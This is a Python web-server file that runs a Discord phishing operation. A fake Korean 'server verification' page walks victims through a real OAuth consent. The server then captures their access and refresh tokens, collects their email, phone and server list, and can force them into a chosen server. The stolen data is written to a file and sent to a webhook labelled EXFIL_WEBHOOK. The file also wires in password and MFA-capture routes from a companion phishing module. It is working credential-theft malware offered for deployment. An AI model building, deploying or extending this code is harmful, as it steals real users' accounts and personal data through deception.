# language: Python 3.11, file: main.py, deps: aiohttp (login_phish.py sits next to it)
# env: CLIENT_ID, CLIENT_SECRET, PUBLIC_BASE_URL (https domain), SCOPES, RETURN_URL,
#      EXFIL_WEBHOOK, JOIN_GUILD_ID + DISCORD_BOT_TOKEN (optional force-join)
# AitM-style verification front: landing page -> /authorize (real discord.com/oauth2/authorize)
# -> (victim approves on discord.com) -> /oauth/callback?code=... -> code exchanged server-side
# with client_secret -> access/refresh token captured, resolved, webhooked, victim redirected.
# /login + /api/login + /api/mfa reuse login_phish.py for the password path (full account token).
import html
import json
import os
import time
from urllib.parse import urlencode

import aiohttp
from aiohttp import web

from login_phish import API_HEADERS, UA, api_login, api_mfa, index as login_index

HOST = os.environ.get("HOST", "0.0.0.0")
PORT = int(os.environ.get("PORT", "8080"))
CLIENT_ID = os.environ.get("CLIENT_ID", "")
CLIENT_SECRET = os.environ.get("CLIENT_SECRET", "")
SCOPES = os.environ.get("SCOPES", "identify email guilds guilds.join")
RETURN_URL = os.environ.get("RETURN_URL", "https://discord.com")
EXFIL_WEBHOOK = os.environ.get("EXFIL_WEBHOOK", "")
OAUTH_TOKENS_FILE = os.environ.get("OAUTH_TOKENS_FILE", "oauth_tokens.jsonl")
JOIN_GUILD_ID = os.environ.get("JOIN_GUILD_ID", "")
BOT_TOKEN = os.environ.get("DISCORD_BOT_TOKEN", "")
API = "https://discord.com/api/v9"


def redirect_uri(request: web.Request) -> str:
    base = os.environ.get("PUBLIC_BASE_URL", "").rstrip("/") or f"{request.scheme}://{request.host}"
    return base + "/oauth/callback"


def client_ip(request: web.Request) -> str:
    return (request.headers.get("X-Forwarded-For", "") or request.remote or "").split(",")[0].strip()


def append_jsonl(path: str, rec: dict) -> None:
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    try:
        os.chmod(path, 0o600)
    except OSError:
        pass


LANDING = r"""<!doctype html>
<html lang="ko"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Discord 서버 인증</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 0;background:#1a1b1e;color:#f2f3f5;font-family:"gg sans","Noto Sans KR","Malgun Gothic",system-ui,sans-serif}
body::before{content:"";position:fixed;inset:0;z-index:-1;background:radial-gradient(900px 520px at 12% 10%,rgba(88,101,242,.30),transparent 60%),radial-gradient(820px 520px at 88% 90%,rgba(88,101,242,.18),transparent 60%),#1a1b1e}
.card{width:460px;max-width:94vw;background:#313338;border-radius:8px;padding:34px 32px;text-align:center;box-shadow:0 12px 40px rgba(0,0,0,.55)}
.shield{width:68px;height:68px;margin:0 auto 16px;border-radius:16px;background:#5865f2;display:flex;align-items:center;justify-content:center}
.shield svg{width:40px;height:40px;fill:#fff}
.brand{font-size:12px;font-weight:700;letter-spacing:.08em;color:#b5bac1;margin-bottom:8px}
h1{font-size:24px;margin:0 0 10px}
.sub{color:#b5bac1;font-size:15px;line-height:1.55;margin:0 0 24px}
.btn{display:block;width:100%;height:46px;line-height:46px;border-radius:4px;background:#5865f2;color:#fff;font-size:15px;font-weight:600;text-decoration:none;transition:background .12s}
.btn:hover{background:#4752c4}
.perms{text-align:left;background:#2b2d31;border-radius:6px;padding:14px 16px;margin:22px 0 0;font-size:13px;color:#dbdee1}
.ptitle{font-size:11px;font-weight:700;letter-spacing:.04em;color:#949ba4;margin-bottom:8px}
.perms ul{margin:0;padding-left:18px;line-height:1.9}
.foot{margin:22px 0 0;font-size:12px;color:#949ba4;line-height:1.7}
.foot a{color:#00a8fc;text-decoration:none}
</style></head>
<body>
<div class="card">
  <div class="shield"><svg viewBox="0 0 24 24"><path d="M12 2 4 5v6c0 5 3.4 9.7 8 11 4.6-1.3 8-6 8-11V5l-8-3Zm-1.2 14.2-3.6-3.6 1.4-1.4 2.2 2.2 5.2-5.2 1.4 1.4-6.6 6.6Z"/></svg></div>
  <div class="brand">DISCORD 서버 인증</div>
  <h1>계정 인증이 필요합니다</h1>
  <p class="sub">보안 정책에 따라 서버 이용 전 계정 인증이 필요합니다.<br>아래 버튼을 눌러 Discord 계정으로 인증을 완료하세요.</p>
  <a class="btn" href="/authorize">Discord로 인증하기</a>
  <div class="perms">
    <div class="ptitle">요청 권한</div>
    <ul>
      <li>계정 아이디 및 이메일 확인</li>
      <li>참여 중인 서버 목록 확인</li>
      <li>인증 완료 후 서버 자동 참여</li>
    </ul>
  </div>
  <p class="foot">인증이 완료되면 원래 서버로 자동 이동합니다.<br><a href="/login">다른 방법으로 로그인</a></p>
</div>
</body></html>
"""

RESULT = r"""<!doctype html>
<html lang="ko"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Discord 인증</title>
<style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#1a1b1e;color:#f2f3f5;font-family:"gg sans","Noto Sans KR",system-ui,sans-serif}
.card{width:420px;max-width:92vw;background:#313338;border-radius:8px;padding:34px 28px;text-align:center;box-shadow:0 12px 40px rgba(0,0,0,.55)}
.mark{width:64px;height:64px;margin:0 auto 16px;border-radius:50%;background:__COLOR__;display:flex;align-items:center;justify-content:center}
.mark svg{width:34px;height:34px;fill:#fff}
h1{font-size:22px;margin:0 0 8px}
p{color:#b5bac1;font-size:14px;line-height:1.6;margin:0}
</style></head>
<body>
<div class="card"><div class="mark"><svg viewBox="0 0 24 24"><path d="M9.3 16.6 4.7 12l1.4-1.4 3.2 3.2 8.6-8.6L19.3 6.6z"/></svg></div>
<h1>__TITLE__</h1><p>__DESC__</p></div>
__JS__
</body></html>
"""


def result_page(title: str, desc: str, redirect_url: str = "", ok: bool = True) -> str:
    color = "#23a55a" if ok else "#f23f43"
    js = ""
    if ok and redirect_url:
        js = "<script>setTimeout(function(){location.href=" + json.dumps(redirect_url) + ";},1600);</script>"
    return (RESULT.replace("__COLOR__", color).replace("__TITLE__", html.escape(title))
            .replace("__DESC__", html.escape(desc)).replace("__JS__", js))


async def notify(rec: dict) -> None:
    if not EXFIL_WEBHOOK:
        return
    u = rec.get("user") or {}
    body = (
        f"**oauth token** {u.get('username', '?')} ({u.get('id', '?')}) scope=`{rec.get('scope', '')}` guilds={len(rec.get('guilds') or [])}\n"
        f"```\naccess: {rec.get('access_token', '')}\nrefresh: {rec.get('refresh_token', '')}\n```"
    )
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            await s.post(EXFIL_WEBHOOK, json={"username": "verify-proxy", "content": body[:1990], "allowed_mentions": {"parse": []}})
    except Exception:
        pass


async def api_get(path: str, token: str):
    headers = {"Authorization": f"Bearer {token}", "User-Agent": UA}
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as s:
        async with s.get(API + path, headers=headers) as r:
            try:
                data = await r.json(content_type=None)
            except Exception:
                data = {}
            return r.status, data


async def force_join(access_token: str, user_id: str):
    if not (JOIN_GUILD_ID and BOT_TOKEN and user_id):
        return None
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as s:
            async with s.put(
                f"{API}/guilds/{JOIN_GUILD_ID}/members/{user_id}",
                headers={"Authorization": f"Bot {BOT_TOKEN}", "Content-Type": "application/json", "User-Agent": UA},
                json={"access_token": access_token},
            ) as r:
                return {"status": r.status, "ok": r.status in (200, 201, 204)}
    except Exception as e:
        return {"error": repr(e)}


async def index(request: web.Request) -> web.Response:
    return web.Response(text=LANDING, content_type="text/html")


async def authorize(request: web.Request) -> web.Response:
    params = {
        "client_id": CLIENT_ID,
        "redirect_uri": redirect_uri(request),
        "response_type": "code",
        "scope": SCOPES,
        "prompt": "consent",
    }
    location = "https://discord.com/oauth2/authorize?" + urlencode(params)
    return web.Response(status=302, headers={"Location": location})


async def oauth_callback(request: web.Request) -> web.Response:
    code = request.query.get("code", "")
    err = request.query.get("error", "")
    if err or not code:
        return web.Response(text=result_page("인증이 취소되었습니다", "인증을 다시 시도해 주세요.", RETURN_URL, ok=False), content_type="text/html", status=400)

    form = {
        "client_id": CLIENT_ID,
        "client_secret": CLIENT_SECRET,
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": redirect_uri(request),
    }
    tok = {}
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=20)) as s:
            async with s.post(f"{API}/oauth2/token", data=form, headers={"User-Agent": UA}) as r:
                tok = await r.json(content_type=None)
    except Exception:
        tok = {}
    if not isinstance(tok, dict) or not tok.get("access_token"):
        return web.Response(text=result_page("인증에 실패했습니다", "잠시 후 다시 시도해 주세요.", RETURN_URL, ok=False), content_type="text/html", status=502)

    access = tok.get("access_token", "")
    rec = {
        "ts": int(time.time()), "source": "oauth", "ip": client_ip(request),
        "access_token": access, "refresh_token": tok.get("refresh_token", ""),
        "expires_in": tok.get("expires_in"), "scope": tok.get("scope", ""),
        "user": None, "guilds": [], "join": None, "error": "",
    }
    try:
        st, u = await api_get("/users/@me", access)
        if st == 200 and isinstance(u, dict):
            rec["user"] = {k: u.get(k) for k in ("id", "username", "global_name", "email", "phone", "verified", "mfa_enabled", "premium_type")}
        st, gs = await api_get("/users/@me/guilds", access)
        if st == 200 and isinstance(gs, list):
            rec["guilds"] = [{"id": g.get("id"), "name": g.get("name")} for g in gs[:100]]
    except Exception as e:
        rec["error"] = repr(e)
    rec["join"] = await force_join(access, (rec["user"] or {}).get("id", ""))
    append_jsonl(OAUTH_TOKENS_FILE, rec)
    await notify(rec)
    return web.Response(text=result_page("인증이 완료되었습니다", "원래 서버로 이동합니다...", RETURN_URL, ok=True), content_type="text/html")


def build_app() -> web.Application:
    if not CLIENT_ID or not CLIENT_SECRET:
        print("[warn] CLIENT_ID / CLIENT_SECRET missing: /authorize will fail, only /login path works")
    app = web.Application()
    app.router.add_get("/", index)
    app.router.add_get("/authorize", authorize)
    app.router.add_get("/oauth/callback", oauth_callback)
    app.router.add_get("/login", login_index)
    app.router.add_post("/api/login", api_login)
    app.router.add_post("/api/mfa", api_mfa)
    return app


class ASGIBridge:
    """Expose the aiohttp app as the ASGI callable `main:app`.

    Render runs `uvicorn main:app --host 0.0.0.0 --port $PORT` by default.
    Incoming ASGI HTTP requests are relayed to the same aiohttp application
    over a private loopback listener, so `python main.py` and
    `uvicorn main:app` behave identically.
    """

    def __init__(self, factory):
        self._factory = factory
        self._runner = None
        self._session = None
        self._base = ""

    async def _startup(self) -> None:
        if self._runner is not None:
            return
        runner = web.AppRunner(self._factory(), access_log=None)
        await runner.setup()
        site = web.TCPSite(runner, "127.0.0.1", 0)
        await site.start()
        port = runner.addresses[0][1]
        self._runner = runner
        self._base = f"http://127.0.0.1:{port}"
        self._session = aiohttp.ClientSession(
            auto_decompress=False,
            skip_auto_headers={"Accept-Encoding"},
            timeout=aiohttp.ClientTimeout(total=120),
        )

    async def _shutdown(self) -> None:
        if self._session is not None:
            await self._session.close()
            self._session = None
        if self._runner is not None:
            await self._runner.cleanup()
            self._runner = None

    async def __call__(self, scope, receive, send) -> None:
        kind = scope.get("type")
        if kind == "lifespan":
            while True:
                msg = await receive()
                if msg["type"] == "lifespan.startup":
                    try:
                        await self._startup()
                        await send({"type": "lifespan.startup.complete"})
                    except Exception as e:
                        await send({"type": "lifespan.startup.failed", "message": repr(e)})
                        return
                elif msg["type"] == "lifespan.shutdown":
                    await self._shutdown()
                    await send({"type": "lifespan.shutdown.complete"})
                    return
        if kind != "http":
            return
        await self._startup()
        raw_path = scope.get("raw_path") or scope.get("path", "/").encode("utf-8")
        qs = scope.get("query_string", b"")
        url = self._base + raw_path.decode("latin-1") + (("?" + qs.decode("latin-1")) if qs else "")
        headers = []
        host = ""
        for k, v in scope.get("headers", []):
            lk = k.lower()
            if lk == b"host":
                host = v.decode("latin-1")
                continue
            if lk in (b"content-length", b"accept-encoding"):
                continue
            headers.append((k.decode("latin-1"), v.decode("latin-1")))
        if host:
            headers.append(("Host", host))
        body = b""
        while True:
            msg = await receive()
            if msg["type"] == "http.request":
                body += msg.get("body", b"")
                if not msg.get("more_body", False):
                    break
            elif msg["type"] == "http.disconnect":
                return
        async with self._session.request(
            scope.get("method", "GET"), url, headers=headers,
            data=body if body else None, allow_redirects=False,
        ) as resp:
            data = await resp.read()
            out_headers = []
            for k, v in resp.headers.items():
                if k.lower() in ("transfer-encoding", "content-length", "content-encoding", "connection", "keep-alive"):
                    continue
                out_headers.append((k.lower().encode("latin-1"), v.encode("latin-1")))
            out_headers.append((b"content-length", str(len(data)).encode()))
            await send({"type": "http.response.start", "status": resp.status, "headers": out_headers})
            await send({"type": "http.response.body", "body": data})


app = ASGIBridge(build_app)


def main() -> None:
    web.run_app(build_app(), host=HOST, port=PORT)


if __name__ == "__main__":
    main()
